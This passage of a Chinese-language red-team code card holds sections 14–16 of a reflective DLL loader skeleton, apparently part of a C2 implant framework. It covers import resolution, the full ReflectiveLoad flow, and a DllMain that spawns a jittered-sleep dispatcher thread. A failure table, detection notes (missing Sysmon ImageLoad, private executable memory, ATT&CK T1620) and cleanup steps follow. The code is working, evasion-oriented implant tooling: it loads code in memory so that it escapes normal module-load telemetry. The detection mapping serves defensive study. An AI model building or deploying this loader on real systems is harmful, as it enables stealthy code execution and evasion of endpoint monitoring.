条件：见卡头前提；目标 DLL 必须以 `/DYNAMICBASE /FIXED:NO` 构建并保留 `.reloc`（`dumpbin /headers` 不应出现重定位剥离标记）；只处理 x64 `DIR64` 与填充项，不处理 32 位 `HIGHLOW`。
检测/噪声：无独立系统事件；重定位写入发生在刚分配的私有尚未执行内存中，进程内与 ETW-TI 可观察内存写入；日志 `reloc.applied` 不记录地址。

### 14. 导入表解析与 IAT 填充

本段遍历导入描述符：校验描述符表与模块名字符串不越过 `SizeOfImage`，用 `g_api.LoadLibraryA` 加载导入模块，按 `OriginalFirstThunk`（为 0 时用 `FirstThunk`）逐项读取序号或 `IMAGE_IMPORT_BY_NAME`，用 `g_api.GetProcAddress` 解析后写入 `FirstThunk` 的 IAT 槽。模块加载被拒返回 `E_PERM`，其余模块缺失、函数未找到、表未终止或 RVA 越界返回 `E_VERIFY`；所有写入在节保护切换之前完成。

```cpp
// udrl_skeleton.cpp 第 14/16 段：导入表解析与 IAT 填充
// ImageStringInRange：确认 RVA 指向的 NUL 结尾字符串完整位于映像范围内；用于模块名与导入名。
static BOOL ImageStringInRange(const BYTE* base, DWORD sizeOfImage, DWORD rva) {
    if (rva >= sizeOfImage) return FALSE;
    DWORD maxLen = sizeOfImage - rva;
    const CHAR* s = (const CHAR*)(base + rva);
    for (DWORD i = 0; i < maxLen; ++i) {
        if (s[i] == '\0') return TRUE;                  // 在映像范围内找到终止符
    }
    return FALSE;                                       // 字符串未终止或越过映像末尾
}

// ResolveImports：解析新映像的导入描述符并填充 IAT；返回 FALSE 时 g_state 保存失败原因。
// 输入 newBase 为已完成节复制与重定位的新映像；使用 g_api 中已解析的 LoadLibraryA/GetProcAddress。
static BOOL ResolveImports(BYTE* newBase, IMAGE_NT_HEADERS64* nt) {
    DWORD sizeOfImage = nt->OptionalHeader.SizeOfImage;
    IMAGE_DATA_DIRECTORY dd = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (!dd.VirtualAddress || dd.Size < sizeof(IMAGE_IMPORT_DESCRIPTOR) ||
        dd.VirtualAddress > sizeOfImage || dd.Size > sizeOfImage - dd.VirtualAddress) {
        SetStatus(3, "E_VERIFY", "import directory invalid");
        return FALSE;
    }
    IMAGE_IMPORT_DESCRIPTOR* desc = (IMAGE_IMPORT_DESCRIPTOR*)(newBase + dd.VirtualAddress);
    for (DWORD idx = 0;; ++idx) {
        // 描述符数组必须留在 import 目录范围内，至少为当前描述符留出完整结构
        if ((idx + 1) * sizeof(IMAGE_IMPORT_DESCRIPTOR) > dd.Size) {
            SetStatus(3, "E_VERIFY", "import descriptor table overflow");
            return FALSE;
        }
        if (desc[idx].Name == 0 && desc[idx].FirstThunk == 0) break;  // 全零描述符为终止
        DWORD nameRva = desc[idx].Name;
        if (!nameRva || !ImageStringInRange(newBase, sizeOfImage, nameRva)) {
            SetStatus(3, "E_VERIFY", "import module name invalid");
            return FALSE;
        }
        const CHAR* dllName = (const CHAR*)(newBase + nameRva);
        HMODULE hMod = g_api.LoadLibraryA(dllName);      // 加载依赖模块（系统/CRT/自备 DLL）
        if (!hMod) {
            DWORD e = g_api.GetLastError();
            if (e == ERROR_ACCESS_DENIED) SetStatus(4, "E_PERM", "LoadLibraryA denied for import module");
            else SetStatus(3, "E_VERIFY", "LoadLibraryA failed for import module");
            return FALSE;
        }
        DWORD intRva = desc[idx].OriginalFirstThunk ? desc[idx].OriginalFirstThunk : desc[idx].FirstThunk;
        DWORD iatRva = desc[idx].FirstThunk;
        if (!intRva || !iatRva || intRva >= sizeOfImage || iatRva >= sizeOfImage) {
            SetStatus(3, "E_VERIFY", "import thunk RVA out of range");
            return FALSE;
        }
        IMAGE_THUNK_DATA64* thunk = (IMAGE_THUNK_DATA64*)(newBase + intRva);
        IMAGE_THUNK_DATA64* iat = (IMAGE_THUNK_DATA64*)(newBase + iatRva);
        DWORD maxBase = intRva > iatRva ? intRva : iatRva;  // 以较大 RVA 计算安全项数上限
        DWORD maxThunks = (sizeOfImage - maxBase) / sizeof(IMAGE_THUNK_DATA64);
        BOOL terminated = FALSE;
        for (DWORD t = 0; t < maxThunks; ++t) {
            ULONGLONG value = thunk[t].u1.AddressOfData;
            if (value == 0) { terminated = TRUE; break; }  // 空槽为 thunk 表终止
            FARPROC fn = NULL;
            if ((value & IMAGE_ORDINAL_FLAG64) == 0) {  // 按名称导入：RVA -> IMAGE_IMPORT_BY_NAME
                if (value >= sizeOfImage ||
                    value + FIELD_OFFSET(IMAGE_IMPORT_BY_NAME, Name) >= sizeOfImage) {
                    SetStatus(3, "E_VERIFY", "import name RVA out of range");
                    return FALSE;
                }
                DWORD nameOfs = (DWORD)value + (DWORD)FIELD_OFFSET(IMAGE_IMPORT_BY_NAME, Name);
                if (!ImageStringInRange(newBase, sizeOfImage, nameOfs)) {
                    SetStatus(3, "E_VERIFY", "import function name invalid");
                    return FALSE;
                }
                fn = g_api.GetProcAddress(hMod, (LPCSTR)(newBase + nameOfs));
                if (!fn) {
                    SetStatus(3, "E_VERIFY", "GetProcAddress failed for import name");
                    return FALSE;
                }
            } else {                                    // 按序号导入：低 16 位为序号
                WORD ord = (WORD)(value & 0xFFFF);
                fn = g_api.GetProcAddress(hMod, (LPCSTR)(ULONG_PTR)ord);
                if (!fn) {
                    SetStatus(3, "E_VERIFY", "GetProcAddress failed for import ordinal");
                    return FALSE;
                }
            }
            iat[t].u1.Function = (ULONGLONG)(ULONG_PTR)fn;  // 写入 IAT 槽，供新映像调用
        }
        if (!terminated) {
            SetStatus(3, "E_VERIFY", "import thunk table unterminated");
            return FALSE;
        }
    }
    WriteJsonLine(0, "imports.resolved", "import descriptors resolved", NULL, 0, FALSE);
    return TRUE;
}
```
条件：见卡头前提；目标 DLL 的导入依赖（如 `kernel32.dll` 与编译产物引用的 CRT DLL）必须在隔离机存在且位数一致；导入表在节保护切换前写入，解析失败会释放新映像。
检测/噪声：`LoadLibraryA` 非系统/非基线 DLL 会触发 Sysmon 7（`ImageLoad`）与模块列表变化，系统 DLL/CRT 通常已在进程或走 KnownDLLs；目标映像自身的模块名不会因反射加载出现在 Sysmon 7，日志 `imports.resolved` 只记阶段。

### 15. `ReflectiveLoad` 主流程与失败清理

本段是 `ReflectiveLoad()` 的编排：先以防重入方式占用 `g_state.initialized`，解析 API 表，取 `__ImageBase` 校验源 PE 头，合并配置，分配新映像并复制节，依次处理重定位、导入与节保护，刷新指令缓存，随后把 `g_api` 与解析后的配置复制到新映像的数据区，最后按 `AddressOfEntryPoint` 调用 `DllMain(newBase, DLL_PROCESS_ATTACH, nullptr)`。任一失败都记录 `loader.fail`、释放已分配的新映像并复位初始化标志；成功时返回新基址并输出 `loader.done`。

```cpp
// udrl_skeleton.cpp 第 15/16 段：ReflectiveLoad 主流程与失败清理
// ReflectiveLoad：完成反射加载全流程；成功返回映射后新映像基址，失败返回 0 并把原因写入 g_state。
// lpParameter 可为 NULL（使用配置层）或指向 loader 提供的 UDRL_CONFIG 覆盖结构。
static ULONG_PTR ReflectiveLoad(LPVOID lpParameter) {
    // 幂等/重入保护：同一进程只允许一次反射加载；新映像 DllMain 不会再次进入本函数
    if (InterlockedCompareExchange(&g_state.initialized, 1, 0) != 0) {
        SetStatus(3, "E_VERIFY", "reflective load already in progress or done");
        return 0;
    }
    // 1) 从 PEB 解析 API 表；此时 API 不可用，失败只能写状态无法写日志
    if (!ResolveAllApis()) {
        InterlockedExchange(&g_state.initialized, 0);
        return 0;
    }
    WriteJsonLine(0, "loader.begin", "ReflectiveLoader entered", NULL, 0, FALSE);
    // 2) 取源映像基址并校验 DOS/NT 头、节表、.reloc 与导入目录
    BYTE* srcBase = (BYTE*)&__ImageBase;
    IMAGE_NT_HEADERS64* nt = NULL;
    DWORD imageSize = 0;
    if (!ValidateSourceImage(srcBase, &nt, &imageSize)) {
        WriteJsonLine(g_state.rc, "loader.fail", "source image validation failed", g_state.err, 0, FALSE);
        InterlockedExchange(&g_state.initialized, 0);
        return 0;
    }
    // 3) 四层配置合并；lpParameter 非空时作为最高优先级覆盖结构
    UDRL_CONFIG cfg;
    if (!ResolveConfig((const UDRL_CONFIG*)lpParameter, &cfg)) {
        WriteJsonLine(g_state.rc, "loader.fail", "configuration validation failed", g_state.err, 0, FALSE);
        InterlockedExchange(&g_state.initialized, 0);
        return 0;
    }
    // 4) 分配新映像并复制头与节；之后每一步失败都需要释放 newBase
    BYTE* newBase = NULL;
    if (!MapImage(srcBase, nt, &newBase)) {
        WriteJsonLine(g_state.rc, "loader.fail", "image mapping failed", g_state.err, 0, FALSE);
        InterlockedExchange(&g_state.initialized, 0);
        return 0;
    }
    // 5) 应用 .reloc 基址重定位（newBase 与旧基址的差值）
    if (!ApplyRelocations(newBase, srcBase, nt)) {
        WriteJsonLine(g_state.rc, "loader.fail", "relocation failed", g_state.err, 0, FALSE);
        g_api.VirtualFree(newBase, 0, MEM_RELEASE);
        InterlockedExchange(&g_state.initialized, 0);
        return 0;
    }
    // 6) 解析导入表并填充新映像 IAT
    if (!ResolveImports(newBase, nt)) {
        WriteJsonLine(g_state.rc, "loader.fail", "import resolution failed", g_state.err, 0, FALSE);
        g_api.VirtualFree(newBase, 0, MEM_RELEASE);
        InterlockedExchange(&g_state.initialized, 0);
        return 0;
    }
    // 7) 按节 Characteristics 设置页保护与头页只读
    if (!ApplySectionProtections(newBase, nt)) {
        WriteJsonLine(g_state.rc, "loader.fail", "section protection failed", g_state.err, 0, FALSE);
        g_api.VirtualFree(newBase, 0, MEM_RELEASE);
        InterlockedExchange(&g_state.initialized, 0);
        return 0;
    }
    // 8) 刷新新映像指令缓存；失败不致命但写 WARN 以便排查
    if (g_api.FlushInstructionCache && g_api.GetCurrentProcess) {
        if (!g_api.FlushInstructionCache(g_api.GetCurrentProcess(), newBase, imageSize)) {
            WriteJsonLine(2, "loader.warn", "FlushInstructionCache returned FALSE", NULL, 0, FALSE);
        }
    }
    // 9) 把 API 表与解析后的配置/状态复制到新映像对应全局（新映像引用自己的数据副本）
    API_TABLE* newApi = (API_TABLE*)((BYTE*)&g_api - srcBase + newBase);
    CopyBytes(newApi, &g_api, sizeof(API_TABLE));
    UDRL_STATE* newState = (UDRL_STATE*)((BYTE*)&g_state - srcBase + newBase);
    CopyBytes(newState, &g_state, sizeof(UDRL_STATE));
    newState->rc = 0;
    newState->err[0] = '\0';
    CopyBytes(&newState->cfg, &cfg, sizeof(UDRL_CONFIG));
    newState->initialized = 2;                           // 新映像 DllMain 不再重复解析配置
    newState->stop = 0;
    newState->thread_id = 0;
    newState->host_module = (HMODULE)newBase;
    // 10) 校验入口点 RVA（头校验已检查），手动调用新映像的 DllMain(DLL_PROCESS_ATTACH)
    DWORD entryRva = nt->OptionalHeader.AddressOfEntryPoint;
    if (entryRva == 0 || entryRva >= imageSize) {
        SetStatus(3, "E_VERIFY", "entry point RVA invalid");
        WriteJsonLine(g_state.rc, "loader.fail", "entry point invalid", g_state.err, 0, FALSE);
        g_api.VirtualFree(newBase, 0, MEM_RELEASE);
        InterlockedExchange(&g_state.initialized, 0);
        return 0;
    }
    typedef BOOL (WINAPI* PFN_DLL_MAIN)(HMODULE, DWORD, LPVOID);
    PFN_DLL_MAIN entry = (PFN_DLL_MAIN)(newBase + entryRva);
    if (!entry((HMODULE)newBase, DLL_PROCESS_ATTACH, NULL)) {
        SetStatus(3, "E_VERIFY", "mapped DllMain(DLL_PROCESS_ATTACH) returned FALSE");
        WriteJsonLine(g_state.rc, "loader.fail", "mapped DllMain failed", g_state.err, 0, FALSE);
        g_api.VirtualFree(newBase, 0, MEM_RELEASE);
        InterlockedExchange(&g_state.initialized, 0);
        return 0;
    }
    // 11) 成功：源映像状态记为完成并返回新基址；新映像线程已由 DllMain 创建
    ClearStatus();
    InterlockedExchange(&g_state.initialized, 2);
    WriteJsonLine(0, "loader.done", "reflective image loaded", NULL, imageSize, TRUE);
    return (ULONG_PTR)newBase;
}
```
条件：见卡头前提；源映像须可写（用于 `g_state` 与 `g_api`）、按映像布局暂存且已满足头校验；`lpParameter` 非空时须指向可读的 `UDRL_CONFIG`；目标进程须允许私有可执行内存与 `CreateThread`。
检测/噪声：成功路径产生 `loader.begin`、各阶段日志与 `loader.done`，失败路径产生 `loader.fail` 与 `g_state` 结果码；新映像以私有内存存在，不进入已加载模块链表，后续由新映像 `DllMain` 创建线程。

### 16. `DllMain`、`Dispatcher` 与导出入口

本段实现 `DllMain` 的 `DLL_PROCESS_ATTACH` 分支：解析 API 表、保存 `hInstance`、调用 `CreateThread(..., DispatcherThreadProc, ...)` 并关闭线程句柄，不等待也不在线程内写日志；`DLL_PROCESS_DETACH` 只把 `g_state.stop` 置 1。`DispatcherThreadProc` 在普通加载路径补齐配置，随后按 `<SLEEP_MS>` 与 `<JITTER>` 计算等待、以 100 ms 分片睡眠并在每个周期写 `dispatcher.tick`；开头写 `dispatcher.start`，收到停止标志写 `dispatcher.exit`。末尾导出 `ReflectiveLoader`、`UdrlLastResult` 与 `UdrlLastErrorText`。

```cpp
// udrl_skeleton.cpp 第 16/16 段：DllMain、Dispatcher 与导出入口
// DispatcherThreadProc：调度线程入口；普通加载时先解析配置，反射加载时直接使用新映像中的配置副本。
// 输入 lpParameter 未使用（保留线程签名）；输出每个休眠周期写 JSON Lines；返回 0 或 1。
static DWORD WINAPI DispatcherThreadProc(LPVOID lpParameter) {
    (void)lpParameter;
    if (g_state.initialized != 2) {                     // 普通 LoadLibrary 路径：线程内合并配置
        UDRL_CONFIG cfg;
        if (!ResolveConfig(NULL, &cfg)) {
            WriteJsonLine(g_state.rc, "dll.fail", "dispatcher config validation failed", g_state.err, 0, FALSE);
            return 1;
        }
        CopyBytes(&g_state.cfg, &cfg, sizeof(UDRL_CONFIG));
        g_state.stop = 0;
        g_state.initialized = 2;
    }
    UDRL_CONFIG cfg;
    CopyBytes(&cfg, &g_state.cfg, sizeof(UDRL_CONFIG)); // 取本地副本，避免期间状态变化
    if (cfg.magic != kUdrlMagic) {
        SetStatus(3, "E_VERIFY", "dispatcher config magic invalid");
        WriteJsonLine(3, "dll.fail", "dispatcher config magic invalid", g_state.err, 0, FALSE);
        return 1;
    }
    CHAR summary[256];
    FormatConfigSummary(summary, (DWORD)sizeof(summary), &cfg);
    CHAR startMsg[320];
    LINE_BUF mb;
    BufInit(&mb, startMsg, (DWORD)sizeof(startMsg));
    BufStr(&mb, "dispatcher started: ");                 // 拼接摘要作为单行 msg
    BufStr(&mb, summary);
    WriteJsonLine(0, "dispatcher.start", startMsg, NULL, 0, FALSE);
    DWORD round = 0;
    while (InterlockedCompareExchange(&g_state.stop, 0, 0) == 0) {
        ULONGLONG tick = g_api.GetTickCount64 ? g_api.GetTickCount64() : 0;
        LONG jitter = (LONG)cfg.jitter;
        LONG span = 100;                                // 无抖动时为 100%
        if (jitter > 0) {
            ULONGLONG range = (ULONGLONG)(2 * jitter + 1);  // 映射到 [-jitter, +jitter] 整数区间
            span = 100 + (LONG)(tick % range) - jitter;
        }
        if (span < 10) span = 10;                       // 抖动上限 90 时保证下界 10%
        ULONGLONG waitMs = ((ULONGLONG)cfg.sleep_ms * (ULONGLONG)span) / 100ULL;
        if (waitMs == 0) waitMs = 1;                    // 防御最小等待为 0
        ULONGLONG left = waitMs;
        while (left > 0 && g_state.stop == 0) {          // 分片睡眠以便及时响应停止标志
            DWORD chunk = left > 100 ? 100 : (DWORD)left;
            g_api.Sleep(chunk);
            left -= chunk;
        }
        if (g_state.stop != 0) break;                    // 收到停止请求立即退出
        ++round;
        WriteJsonLine(0, "dispatcher.tick", "sleep cycle complete (skeleton, no network I/O)", NULL, 0, FALSE);
    }
    WriteJsonLine(0, "dispatcher.exit", "dispatcher stop flag observed", NULL, 0, FALSE);
    return 0;
}

// DllMain：DLL 入口；PROCESS_ATTACH 时解析 API 表并创建 Dispatcher 线程，PROCESS_DETACH 时置停止标志。
// 不在加载器锁内解析配置、写日志或加载模块；CreateThread 调用按本卡清单行要求保留并说明风险。
extern "C" BOOL WINAPI DllMain(HINSTANCE hInstance, DWORD fdwReason, LPVOID lpReserved) {
    (void)lpReserved;
    if (fdwReason == DLL_PROCESS_ATTACH) {
        if (!ResolveAllApis()) return FALSE;            // 无 API 表无法创建线程
        g_state.host_module = hInstance;
        HANDLE hThread = g_api.CreateThread(NULL, 0, DispatcherThreadProc, NULL, 0, &g_state.thread_id);
        if (!hThread) {
            SetStatus(2, "E_INTERNAL", "CreateThread failed in DllMain");
            return FALSE;                               // 线程创建失败让加载返回失败
        }
        g_api.CloseHandle(hThread);                     // 关闭句柄不终止已创建线程
        return TRUE;
    }
    if (fdwReason == DLL_PROCESS_DETACH) {
        InterlockedExchange(&g_state.stop, 1);          // 通知 Dispatcher 退出
    }
    return TRUE;
}

// ReflectiveLoader：对外导出的反射加载入口；返回映射后的新映像基址，失败返回 0。
extern "C" __declspec(dllexport) ULONG_PTR WINAPI ReflectiveLoader(LPVOID lpParameter) {
    return ReflectiveLoad(lpParameter);
}

// UdrlLastResult：返回最近一次结果的 D02 退出码分类（0–4），供自备加载器判定失败面。
extern "C" __declspec(dllexport) DWORD WINAPI UdrlLastResult(VOID) {
    return g_state.rc;
}

// UdrlLastErrorText：返回内部错误短码与说明文本（NUL 结尾），不保证线程安全只读快照。
extern "C" __declspec(dllexport) const CHAR* WINAPI UdrlLastErrorText(VOID) {
    return g_state.err;
}
```
条件：见卡头前提；`DllMain` 在 Windows 加载器锁内执行，`CreateThread` 按本卡要求保留，存在死锁/启动顺序风险，仅在隔离靶场自有进程验证；`Dispatcher` 不进行网络、文件或注册表操作，停止依赖进程退出或 `DLL_PROCESS_DETACH`。
检测/噪声：`DllMain` 创建线程的起始地址位于私有映射映像而非已加载模块；ETW 进程/线程事件与调试器可见该线程启动；Sysmon 7 不会为反射映像产生 `ImageLoad`，普通 `LoadLibrary` 演示路径则会正常出现该 DLL 的 `ImageLoad`（属演示模式噪声）；`dispatcher.tick` 日志按周期增长。

## 预期行为与失败分支

| 情况 | 程序行为 | 返回/结果码与短码 |
| --- | --- | --- |
| 自备加载器按映像布局暂存原始 DLL 并调用 `ReflectiveLoader(NULL)` | 解析 API 表、校验源映像、合并全局/JSON/环境配置、分配并展开新映像、应用 `.reloc` 与导入、恢复节保护、调用新映像 `DllMain(DLL_PROCESS_ATTACH)`；新映像 `DllMain` 创建线程进入 `Dispatcher()` 并输出 `dispatcher.start` | `ReflectiveLoader` 返回非零新基址；`UdrlLastResult()` 为 0 / `E_OK` |
| `lpParameter` 指向合法 `UDRL_CONFIG` | 最高优先级覆盖全局/JSON/环境层，配置写入新映像副本并用于 `Dispatcher()` | 返回非零新基址；结果 0 / `E_OK` |
| JSON 文件不存在且未设置 `CSKF_CONFIG` | 跳过文件层继续环境变量与全局配置；默认 `./cskf.json` 缺失不失败 | 0 / `E_OK`（若其余层合法） |
| `CSKF_CONFIG` 显式路径不存在或不可读 | 文件层拒绝，不进入映射 | 返回 0；结果 1 / `E_ARG`（不存在）或 4 / `E_PERM`（拒绝访问） |
| JSON 含 BOM、非 UTF-8、语法错误、重复键、顶层非对象、未知字段为嵌套对象/数组、超过 1 MiB、空文件 | 解析阶段拒绝，未分配新映像 | 返回 0；结果 3 / `E_JSON` |
| JSON 已知字段类型不符（如 `c2_port` 为字符串） | 字段类型校验拒绝 | 返回 0；结果 3 / `E_VERIFY` |
| 环境变量数字解析失败（含溢出） | 环境层拒绝 | 返回 0；结果 3 / `E_VERIFY` |
| 端口为 0/越界、`sleep_ms` 越界、`jitter` 越界、host 含 `/` 或超过 63 字符、uri 不合法 | 最终校验拒绝 | 返回 0；结果 1 / `E_ARG` |
| 配置 `magic` 不符（全局常量被破坏或 `lpParameter` 结构错误） | 校验拒绝，不映射 | 返回 0；结果 3 / `E_VERIFY` |
| 源映像缺 MZ/PE 签名、非 x64、非 PE32+、节数/对齐/范围非法、缺 `.reloc` 或导入目录、入口点为 0/越界 | 头校验拒绝，不分配内存 | 返回 0；结果 3 / `E_VERIFY` |
| `.reloc` 类型不支持、块大小非法、目标越界或未对齐 | 释放新映像，停止加载 | 返回 0；结果 3 / `E_VERIFY` |
| 导入模块缺失、导入名/序号解析失败、导入表越界或未终止 | 释放新映像，停止加载 | 返回 0；结果 3 / `E_VERIFY`（`LoadLibraryA` 访问拒绝为 4 / `E_PERM`） |
| `VirtualAlloc`/`VirtualProtect` 被进程缓解策略拒绝 | 释放已分配内存（若已分配），停止加载 | 返回 0；结果 4 / `E_PERM` |
| `CreateThread` 在 `DllMain` 失败 | 新映像 `DllMain` 返回 FALSE，`ReflectiveLoad` 释放新映像 | 返回 0；结果 3 / `E_VERIFY`（`DllMain` 写 `E_INTERNAL` 状态）；普通加载路径 `DllMain` 返回 FALSE、结果 2 / `E_INTERNAL` |
| `Dispatcher` 因进程退出或 `DLL_PROCESS_DETACH` 收到停止标志 | 100 ms 分片睡眠尽快结束，输出 `dispatcher.exit`；无网络或文件状态需要恢复 | 线程返回 0；结果保持 0 / `E_OK` |
| 普通 `LoadLibrary` 测试路径（非反射） | `DllMain` 解析 API、创建线程；线程内合并配置并输出日志；此路径会产生 Sysmon 7 的该 DLL 加载事件，仅用于验证导出与线程链 | 导出 `UdrlLastResult()` 为 0 / `E_OK`（配置合法时） |

## 对应检测观测

以下观测点按库内 [进程注入家族：检测映射](../../../../检测响应/内存与执行环境/进程注入家族/检测映射.md) 与 [机制与源码拆解](../../../../检测响应/内存与执行环境/进程注入家族/机制与源码拆解.md) 第 4、7 节整理；本卡只做文档核对，未在实机采集事件，事件号、字段名与规则名以目标 Windows 版本 manifest 与库内检测映射为准，规则名与阈值**写卡时回填**。

- **Sysmon 7 缺失的映像加载**：反射加载不调用 `LdrLoadDll`，映射后的新映像不会出现在已加载模块链表，也不会产生指向该私有映像的 Sysmon 7（`ImageLoad`）。因此“进程中出现可执行代码与新线程，但原始 DLL 路径没有对应的 `ImageLoad`（或只有加载器自身/系统 DLL 的 7 事件）”是核心线索；须先按 Sysmon 1（`ProcessCreate`）确认加载器进程与时间窗，再核对 7 事件。普通 `LoadLibrary` 演示路径会产生 7 事件，需与本卡反射路径分开记录，不能把演示噪声当作反射加载特征。字段与配置见 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[模块化 Sysmon 检测配置说明](../../../../检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/README.md)；规则名与映射位置**写卡时回填**。
- **私有可执行内存页**：`MapImage` 与 `ApplySectionProtections` 使新映像以 `MEM_PRIVATE` 形式出现，最终包含 `PAGE_EXECUTE_READ`/`PAGE_EXECUTE_READWRITE` 的代码节与 `PAGE_READWRITE` 的数据节；`VirtualQueryEx`/内存扫描可见私有区中的 `MZ`/PE 头、节表以及导出名称 `ReflectiveLoader`、`g_udrlConfig` 与 API 名相关字符串。可观测点包括 ETW-TI 的 `NtAllocateVirtualMemory`/`NtProtectVirtualMemory`/`NtFlushInstructionCache`（字段随 build 变化，需 Anti-Malware PPL/LightProtection 等消费权限）、内存扫描工具对 `MEM_PRIVATE + PAGE_EXECUTE*` 区域与“无模块对应的 PE”命中；误报来自 JIT、CLR 动态代码、合法解包器与自修改程序，需结合时间窗与线程起始地址判读。对应规则名与阈值**写卡时回填**。
- **线程起始地址不在已加载模块**：`DllMain` 的 `CreateThread` 使新线程入口 `DispatcherThreadProc` 位于私有映射映像地址范围而非任何已加载模块范围；ETW 的线程创建/启动事件、调试器线程列表与调用栈可见 `StartAddress` 不落在模块区间，`Dispatcher` 的调用栈还包含私有映像帧。若自备加载器通过远程线程调用 `ReflectiveLoader`，则另见 Sysmon 8（`CreateRemoteThread`，`TargetImage`、`StartAddress`、`SourceImage`）与 10（`ProcessAccess`）；若在本地线程调用，Sysmon 8 不触发，需结合 ETW 与内存扫描，不要因 Sysmon 无 8 事件判为无行为。对应规则名与阈值**写卡时回填**。
- **导出表与字符串特征**：编译产物 PE 导出名称表与映像内存中包含明文 `ReflectiveLoader`，`g_udrlConfig`、`UdrlLastResult`、`UdrlLastErrorText` 与配置魔数 `UDRL` 字节（小端 `0x4C525544`）可作为 YARA/内存扫描候选；`ReflectiveLoader` 字符串也出现在 PE 导出名称区与头结构附近。误报条件包括演示程序、安全研究样本与自写加载器；检测应限定在授权测试样本或异常目录产物中，不把单一字符串当作恶意判定。规则与特征位置**写卡时回填**，可参考库内 [进程注入家族：检测映射](../../../../检测响应/内存与执行环境/进程注入家族/检测映射.md) 第 36 行的反射加载器特征说明与 [ReflectiveDLLInjection 拆解注释](../../../../检测响应/内存与执行环境/进程注入家族/拆解注释/ReflectiveDLLInjection-反射加载器.md)。
- **配置与日志线索**：`stderr` JSON Lines 日志含 `component=udrl`、`loader.begin`/`config.loaded`/`image.mapped`/`loader.done`/`dispatcher.start` 等事件名与配置摘要；这些是测试程序自产记录，不是系统遥测，可作为隔离靶场对照验证的辅助证据，但不能替代进程/内存遥测。配置字符串 `<C2_HOST>` 等在实际构建后进入 `.rdata` 的 `g_udrlConfig`，内存扫描可按结构偏移或魔数定位只读配置，注意测试默认回环地址也会出现，属预期噪声。
- **ATT&CK 回填**：`T1620`（Reflective Code Loading，<https://attack.mitre.org/techniques/T1620/>）；若配合远程线程/进程注入使用，关联 `T1055`（Process Injection，<https://attack.mitre.org/techniques/T1055/>）；如后续加入内存中加密/混淆可关联 `T1027`（Obfuscated Files or Information，<https://attack.mitre.org/techniques/T1027/>）。库内对应检测映射见 [进程注入家族：检测映射](../../../../检测响应/内存与执行环境/进程注入家族/检测映射.md) 反射加载行与 [T1620 与 T1106 反射加载和本机 API 执行注释](../../../../检测响应/内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)；该卡专属规则名与映射条目**写卡时回填**。

## 清理与回滚

- 停止与释放：在隔离机结束自建加载器进程（进程退出会回收所有私有映射页与 `Dispatcher` 线程）；若走普通 `LoadLibrary` 演示路径，等待进程退出或调用 `FreeLibrary` 触发 `DLL_PROCESS_DETACH`，`g_state.stop` 置 1 后 `Dispatcher` 在 100 ms 内退出并写 `dispatcher.exit`。本骨架不导出卸载函数，手动映射的新映像无独立卸载接口，测试结束以终止宿主进程为清理方式；不保留跨进程映射。
- 删除测试产物：删除编译产生的 `udrl_skeleton.dll`、`udrl_skeleton.obj`、`udrl_skeleton.exp`、`udrl_skeleton.lib`、`udrl_skeleton.pdb`、临时 `cskf.json`、重定向得到的日志文件与自备加载器产物；核对仓库中只保留本卡 Markdown，无二进制、日志或配置残留。
- 清除临时环境：在测试 shell 中移除临时设置的 `CSKF_C2_HOST`、`CSKF_C2_PORT`、`CSKF_SLEEP_MS`、`CSKF_JITTER`、`CSKF_CONFIG`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_C2_HOST CSKF_C2_PORT CSKF_SLEEP_MS CSKF_JITTER CSKF_CONFIG`），确认 `Get-ChildItem Env:CSKF_*` / `env | grep CSKF_` 为空。
- 复验：进程退出后用 `Get-Process` 确认自建加载器进程已结束；确认测试目录无编译产物与日志残留；重新执行 `dumpbin /exports udrl_skeleton.dll` 可在编译后核对导出清单，清理阶段则以目录清空与进程列表为准。若测试中临时启用 Sysmon/ETW 采集或修改配置，用测试前备份恢复并停止自建会话、删除采集副本；确认隔离机没有残留服务、计划任务、注册表项或自建证书（本卡不创建这些对象）。必要时回滚到测试前虚拟机快照。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（卡头、代码单元、收尾四节与写入边界）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）、[代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线）。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-92 需求行与交付约定）、[控制通道与远程任务代码卡 README](../README.md)（`framework/` 目录与 R-C2X-92 规划；本次按限制只写本卡文件，未改 README 与交接表）。
- [进程注入家族：机制与源码拆解](../../../../检测响应/内存与执行环境/进程注入家族/机制与源码拆解.md) 第 4 节（`ReflectiveDLLInjection` 与 `sRDI` 对比、PEB/导出解析、重定位与导入处理、限制条件）、[进程注入家族：检测映射](../../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)（反射加载行、Sysmon 7 缺失、私有可执行内存、内存扫描与特征说明）。
- [ReflectiveDLLInjection 反射加载器拆解注释](../../../../检测响应/内存与执行环境/进程注入家族/拆解注释/ReflectiveDLLInjection-反射加载器.md)、[T1620 与 T1106 反射加载和本机 API 执行注释](../../../../检测响应/内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)：反射加载器入口搜索、托管/原生反射加载差异与检测方向（静态阅读，未复制上游代码）。
- [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[模块化 Sysmon 检测配置 README](../../../../检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/README.md)：Sysmon 7/8/10/11 字段与配置前提说明（字段以目标版本 manifest 为准）。

### 官方文档与上游出处（取得日期 2026-12-22）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| PE Format（Microsoft Learn） | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/debug/pe-format> | 在线文档，2026-12-22 取得 | 文档 CC BY 4.0 |
| Dynamic-Link Library Best Practices；DllMain | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-best-practices>；<https://learn.microsoft.com/en-us/windows/win32/dlls/dllmain> | 在线文档，2026-12-22 取得 | 文档 CC BY 4.0 |
